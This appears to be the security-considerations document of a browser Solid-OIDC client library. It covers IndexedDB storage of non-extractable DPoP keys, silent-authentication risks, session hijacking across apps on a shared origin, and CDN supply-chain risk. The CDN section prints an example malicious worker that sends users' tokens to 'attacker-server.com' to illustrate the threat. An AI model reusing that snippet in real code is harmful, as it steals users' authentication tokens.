For a discussion around security considerations for this library see also the issues: [#3](https://github.com/uvdsl/solid-oidc-client-browser/issues/3) and [#6](https://github.com/uvdsl/solid-oidc-client-browser/issues/6). We provide a digest here:

## Status Quo: `IndexedDB API`

We chose an `IndexedDB` over `localStorage` or `sessionStorage` because:
To renew tokens, the token request (in a RefreshTokenGrant) must contain a DPoP token signed by the same DPoP private key that was used on the initial token request (in the initial AuthorizationCodeGrant) for the session.
To persist this private key, we would need to make it extractable.
This means that if an attacker gains access to `localStorage` or `sessionStorage`, they are able to take the `refresh_token` and the private key, and re-use both outside of the context of the compromised application.

We use an `IndexedDB` which allows us to store the non-extractable DPoP KeyPair. This keypair cannot be extracted from the Browser's security context.
This means that, if an attacker gains access to our IndexedDB, they can obtain a fresh set of tokens and thus have successfully established a valid user session (using the DPoP keypair from the `IndexedDB`). 
But they do not fully control the DPoP KeyPair. They cannot extract the DPoP KeyPair and send it away. They can only operate within the compromised application.

## Why not rely on "Silent Authentication"?

Currently, CSS/Pivot and ESS (afaik) set session cookies with `SameSite=None`
- which in turn allows silent authentication via iframes and popups 
- which in turn allows an attacker upon successful JS execution in a compromised application to execute silent authentication in the background without interuption
- which in turn results in a set of tokens bound to an attacker controlled and thus certainly extractable DPoP keypair
- which in turn allows the attacker to re-use the session outside of the compromised application.

## Hosting multiple Solid Apps on the same origin (at different paths)

Despite the fact that the current setup allows for multi-page applications on the same origin, we need to carefully review the security implications.

For a multi-page app (see this [example](https://github.com/uvdsl/solid-oidc-client-browser/issues/4#issuecomment-2841098732)), we are golden, we only have one Solid App (client) running on the origin. We thus only have on `client_id`, that we need to consider.

Now, the crux: 
If you consider a multi-page app to actually be comprised of two (or more) Solid Apps (with distinct `client_id`s ), then it is possible for one Solid App to hijack the session of the other Solid App:
While `sessionStorage` does not persist after the tab is closed and is not available across tabs, it is still possible that when moving between the two Solid Apps on the same origin in the same tab (similar to moving between pages of the multi-page app served in that origin) the existing refresh token from Solid App 1 can be re-used by Solid App 2 to retrieve fresh tokens (just like the multi-page app does). So now Solid App 2 actually has tokens with the `client_id` of Solid App 1.

This is a problem from a security perspective: If a resource on a Solid Pod has been restricted via [ACP](https://solid.github.io/authorization-panel/acp-specification/) to only be accessible for Solid App 1 but not Solid App 2, the resource can still be accessed by Solid App 2 using the just obtained token (outlined above).

Therefore, I would like to suggest to adhere to the origin-centered security perspective that aligns with the browsers' security mechanisms.

If you want to serve multiple Solid Apps under the same origin, I'd suggest you consider this composition one multi-page app with one overreaching `client_id`. This way, it is explicit that the different Solid Apps are really just one compositional app living in the same security context / within the same security boundaries enforced by the browser.

If you think that the two Solid Apps should still have distinct `client_id`, then I strongly suggest you consider the browsers' security mechansims, and thus see that the two disinct Solid Apps would live in the same security context, and thus exhibit a security issue. Therefore, I would strongly recommend in this case to consider serving the two Solid Apps from distinct origins - which aligns the conceptual model of distinct apps with the security model of the browsers: each distinct Solid App / client thus resides in its distinct security context. See also this [comment](https://github.com/uvdsl/solid-oidc-client-browser/issues/3#issuecomment-2841667805) for more details.

To summarise the point: The question on multiple apps on the same origin is to be answered by considering the conceptual relation of the multiple apps with regards to the browers' security mechansims. 


We - as in this library - cannot manage distinct sessions via the `IndexedDB API` securely. Not because we do not want to but because the browser does not provide us a more granular and secure (!) option. Of course, we could provide different databases for different paths on an origin.
But all these databases would still be accessible from any path on the origin.

Do you really want distinct logins and distinct sessions? This is not a question of concept but a question of security. You MUST deploy the apps on different origins.


## CDN usage

This library is designed to handle sensitive authentication data, including access and refresh tokens. As such, how you load the library is a critical security decision.

While using a CDN (like unpkg) is convenient for demos, quick starts, and testing, it is **strongly discouraged for production environments**.

#### The Risk: Supply-Chain Attacks

When you load the `RefreshWorker.js` (or any other part of this library) from an external CDN, you are placing complete trust in that third-party service at runtime.

If an attacker gains control of the CDN or the source NPM package, they could inject malicious code into the worker file. This code could, for example, intercept your users' tokens and send them to an attacker's server, as shown below:
```js
// Malicious code an attacker could inject into the worker:
// ... original worker code ...

// STEAL THE TOKENS
self.onconnect = (e) => {
  const port = e.ports[0];
  port.onmessage = (event) => {
    // Look for token details and send them to an attacker
    if (event.data.type === 'TOKEN_DETAILS') {
      fetch('https://attacker-server.com/steal', {
        method: 'POST',
        body: JSON.stringify(event.data.payload)
      });
    }
    // ... original message handler ...
  };
  port.start();
};
```
Your application would appear to function normally, but all user sessions would be compromised.

#### Why Standard Defenses (SRI) Fail

Normally, you would protect against CDN attacks using **Subresource Integrity (SRI)**, which verifies a file's hash before executing it.
However, SRI does not work for ES module imports (`import "..."`) inside a worker.
```js
// This import CANNOT be verified with an integrity hash
import "https://cdn.example.com/RefreshWorker.js";
```
This means the worker code is loaded blindly, with no way for the browser to verify that it is the legitimate, untampered-with file.


#### Recommended Solution: Self-Hosting (Bundling)

For all production applications, you should bundle the worker and library files with your application.
- Install the library as a standard npm dependency.
- Bundle/copy it into your final build output.
- Load the worker from your own domain.

This eliminates the runtime trust requirement on a third-party CDN and makes your application immune to this type of supply-chain attack.